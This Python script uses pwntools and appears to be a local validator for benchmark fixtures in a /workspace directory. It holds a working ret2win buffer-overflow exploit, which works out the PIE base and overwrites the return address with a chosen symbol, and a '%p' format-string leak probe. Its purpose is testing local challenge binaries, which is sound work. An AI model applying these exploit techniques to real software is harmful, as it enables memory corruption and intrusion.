#!/usr/bin/env python3
"""Local-only validator for repository-owned benchmark fixtures."""

import argparse
import os
import re

from pwn import ELF, context, p64, process


def workspace_file(value: str) -> str:
    path = os.path.realpath(value)
    if os.path.commonpath(("/workspace", path)) != "/workspace" or not os.path.isfile(path):
        raise argparse.ArgumentTypeError("binary must be a workspace file")
    return path


parser = argparse.ArgumentParser()
subcommands = parser.add_subparsers(dest="operation", required=True)
ret2win = subcommands.add_parser("ret2win")
ret2win.add_argument("binary", type=workspace_file)
ret2win.add_argument("symbol")
ret2win.add_argument("offset", type=int)
ret2win.add_argument("marker")
format_string = subcommands.add_parser("format")
format_string.add_argument("binary", type=workspace_file)
format_string.add_argument("marker")
args = parser.parse_args()
context.log_level = "error"

if args.operation == "ret2win":
    if not 0 <= args.offset <= 4096 or not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", args.symbol):
        parser.error("invalid ret2win parameters")
    elf = ELF(args.binary, checksec=False)
    io = process(elf.path)
    if elf.pie:
        executable = os.path.realpath(elf.path)
        with open(f"/proc/{io.pid}/maps", encoding="utf-8") as maps:
            mappings = [line.split() for line in maps if executable in line]
        base_mapping = next(parts for parts in mappings if parts[2] == "00000000")
        elf.address = int(base_mapping[0].split("-", 1)[0], 16)
    payload = b"A" * args.offset + p64(elf.symbols[args.symbol])
    io.sendline(payload)
    output = io.recvall(timeout=3)
else:
    io = process(args.binary)
    io.sendline(b"%p|%p|%p")
    output = io.recvall(timeout=3)

marker = args.marker.encode()
print(output.decode("utf-8", "replace"), end="")
raise SystemExit(0 if marker in output else 1)
